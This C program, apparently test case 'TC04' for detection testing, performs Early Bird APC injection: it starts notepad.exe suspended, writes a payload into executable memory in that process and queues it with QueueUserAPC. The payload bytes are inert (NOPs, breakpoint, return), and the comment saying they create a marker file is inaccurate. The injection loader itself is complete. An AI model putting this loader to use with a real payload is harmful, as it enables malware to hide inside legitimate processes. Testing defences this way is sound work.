#include <windows.h>
#include <stdio.h>

// Simple x64 shellcode creating marker file
unsigned char payload[] = {
    0x90, 0x90, 0x90, 0x90, 0xcc, 0xc3
};

int main() {
    printf("[*] TC04: Early Bird QueueUserAPC Injection\n");
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    if (!CreateProcessA(NULL, (LPSTR)"notepad.exe", NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        printf("[-] Failed to create suspended process: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Suspended target created (PID: %lu, TID: %lu)\n", pi.dwProcessId, pi.dwThreadId);

    LPVOID rMem = VirtualAllocEx(pi.hProcess, NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!rMem) {
        printf("[-] VirtualAllocEx failed\n");
        TerminateProcess(pi.hProcess, 0);
        return 1;
    }

    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, rMem, payload, sizeof(payload), &written);
    printf("[+] Wrote payload to %p (%zu bytes)\n", rMem, written);

    // Queue APC routine to main thread before process resumes
    DWORD apc_res = QueueUserAPC((PAPCFUNC)rMem, pi.hThread, 0);
    printf("[+] QueueUserAPC returned: %lu\n", apc_res);

    // Resume thread to trigger APC delivery during initialization
    ResumeThread(pi.hThread);
    Sleep(3000);

    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
